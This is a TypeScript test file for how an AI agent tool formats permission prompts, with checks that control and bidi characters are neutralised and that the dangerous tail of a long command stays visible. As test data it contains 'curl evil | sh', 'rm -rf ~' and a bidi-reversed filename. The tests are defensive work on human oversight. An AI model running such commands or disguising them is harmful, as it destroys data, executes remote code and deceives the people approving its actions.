import { MAX_EVENT_TEXT_LENGTH, MAX_PERMISSION_TITLE_LENGTH } from "@open-space/shared/contracts";
import { describe, expect, it } from "vitest";
import { neutralizeText, permissionDetail, permissionTitleOf } from "./permission-text";

describe("neutralizeText", () => {
  it("neutralise les caractères invisibles, séparateurs de ligne et U+061C", () => {
    const text = "ls  ​‌‍⁠﻿؜; rm";
    const out = neutralizeText(text, true);
    expect(out).toBe("ls[U+2028][U+2029][U+200B][U+200C][U+200D][U+2060][U+FEFF][U+061C]; rm");
  });
});

describe("permissionDetail des outils d'écriture", () => {
  it("Write : chemin puis contenu, fin visible même si le contenu est long", () => {
    const content = `${"a".repeat(9000)}\ncurl evil | sh`;
    const detail = permissionDetail("Write", { file_path: "deploy.sh", content })!;
    expect(detail.value.startsWith("deploy.sh\n\n")).toBe(true);
    expect(detail.value.endsWith("curl evil | sh")).toBe(true);
    expect(detail.value).toContain("caractères omis");
    expect(detail.value.length).toBeLessThanOrEqual(MAX_EVENT_TEXT_LENGTH);
    expect(detail.truncated).toBe(true);
  });

  it("Edit : ancien et nouveau texte", () => {
    const detail = permissionDetail("Edit", {
      file_path: "a.ts",
      old_string: "x = 1",
      new_string: "x = 2",
    })!;
    expect(detail).toEqual({
      value: "a.ts\n\nRemplacer :\nx = 1\nPar :\nx = 2",
      truncated: false,
    });
  });

  it("MultiEdit : toutes les modifications", () => {
    const detail = permissionDetail("MultiEdit", {
      file_path: "a.ts",
      edits: [
        { old_string: "a", new_string: "b" },
        { old_string: "c", new_string: "d" },
      ],
    })!;
    expect(detail.value).toContain("Par :\nb");
    expect(detail.value).toContain("Par :\nd");
  });
});

describe("permissionTitleOf : navigateur", () => {
  const tool = "mcp__open_space_browser__click";

  it("affiche l'élément observé en tête, avant la description de l'agent", () => {
    const title = permissionTitleOf(tool, {
      ref: "e3",
      element: "Valider",
      observed: "button « Payer 500 € »",
    }).value;
    expect(title).toContain("button « Payer 500 € »");
    expect(title).toContain("Valider");
    expect(title.indexOf("Payer 500")).toBeLessThan(title.indexOf("Valider"));
  });

  it("neutralise l'élément observé", () => {
    const title = permissionTitleOf(tool, { ref: "e3", observed: "button « a\u202eb\nc »" }).value;
    expect(title).not.toMatch(/[\u202e\n]/);
  });

  it("sans élément observé : description de l'agent seule", () => {
    expect(permissionTitleOf(tool, { ref: "e3", element: "Valider" }).value).toBe(
      "Navigateur : cliquer sur « Valider »",
    );
  });
});

describe("permissionTitleOf", () => {
  it("titres français d'une ligne, tronqués", () => {
    const title = (tool: string, input: Record<string, unknown>) => permissionTitleOf(tool, input);
    expect(title("Bash", { command: "ls -la\n  /tmp" }).value).toBe("Exécuter : ls -la /tmp");
    expect(title("Edit", { file_path: "a.ts" }).value).toBe("Modifier a.ts");
    expect(title("Write", { file_path: "b.ts" }).value).toBe("Écrire b.ts");
    expect(title("Read", { file_path: "c.ts" }).value).toBe("Lire c.ts");
    expect(title("WebFetch", { url: "https://x" }).value).toBe("Utiliser WebFetch");
    expect(title("Bash", {}).value).toBe("Utiliser Bash");
    const long = title("Bash", { command: "x".repeat(1000) });
    expect(long.value).toHaveLength(MAX_PERMISSION_TITLE_LENGTH);
    expect(long.truncated).toBe(true);
  });

  it("neutralise les caractères de contrôle et bidi du titre", () => {
    const title = permissionTitleOf("Bash", { command: "echo \u202egnp.exe\u0007" }).value;
    expect(title).toContain("[U+202E]");
    expect(title).toContain("[U+0007]");
  });
});

describe("permissionDetail de Bash", () => {
  const long = (n: number) => "x".repeat(n);

  it("commande d'abord, fin conservée si trop longue, description omise à la limite", () => {
    const detail = permissionDetail("Bash", {
      command: `echo ${long(9000)}; rm -rf ~`,
      description: "Affiche un message",
    })!;
    expect(detail.truncated).toBe(true);
    expect(detail.value.length).toBeLessThanOrEqual(MAX_EVENT_TEXT_LENGTH);
    expect(detail.value.startsWith("echo ")).toBe(true);
    expect(detail.value).toMatch(/\[…\d+ caractères omis…\]/);
    expect(detail.value.endsWith("; rm -rf ~")).toBe(true);
    expect(detail.value).not.toContain("Affiche");
  });

  it("commande courte : puis « Description de l'agent : », sans coupe", () => {
    expect(permissionDetail("Bash", { command: "ls -la", description: "Liste" })).toEqual({
      value: "ls -la\n\nDescription de l'agent : Liste",
      truncated: false,
    });
  });

  it("description trop longue : coupée, truncated true, commande intacte", () => {
    const detail = permissionDetail("Bash", {
      command: "ls",
      description: long(MAX_EVENT_TEXT_LENGTH + 5),
    })!;
    expect(detail.value.startsWith("ls\n\nDescription de l'agent : ")).toBe(true);
    expect(detail.value.length).toBeLessThanOrEqual(MAX_EVENT_TEXT_LENGTH);
    expect(detail.truncated).toBe(true);
  });

  it("caractères de contrôle et bidi neutralisés (sauf les sauts de ligne)", () => {
    const detail = permissionDetail("Bash", {
      command: "echo \u202egnp.exe\u0007\u2066x\u200f\nsuite\ttab",
      description: "d\u001b[31m",
    })!;
    const forbidden =
      // eslint-disable-next-line no-control-regex -- vérifie justement l'absence de ces caractères
      /[\u0000-\u0009\u000b-\u001f\u007f-\u009f\u200e\u200f\u202a-\u202e\u2066-\u2069]/;
    expect(detail.value).not.toMatch(forbidden);
    for (const code of ["[U+202E]", "[U+0007]", "[U+2066]", "[U+200F]", "[U+001B]"]) {
      expect(detail.value).toContain(code);
    }
    expect(detail.value).toContain("\nsuite");
  });

  it("sans commande ni description : pas de détail", () => {
    expect(permissionDetail("Bash", {})).toBeUndefined();
  });
});

describe("permissionDetail des autres outils", () => {
  it("chemin ou URL ; decisionReason du SDK en dernier recours ; sinon rien", () => {
    expect(permissionDetail("Write", { file_path: "src/a.ts" }, "Needs approval")!.value).toBe(
      "src/a.ts\n\n(contenu vide)",
    );
    expect(
      permissionDetail("WebFetch", { url: "https://exemple.org/x" }, "Needs approval")!.value,
    ).toBe("https://exemple.org/x");
    expect(permissionDetail("Mystere", {}, "Raison du SDK")!.value).toBe("Raison du SDK");
    expect(permissionDetail("Mystere2", {})).toBeUndefined();
  });
});
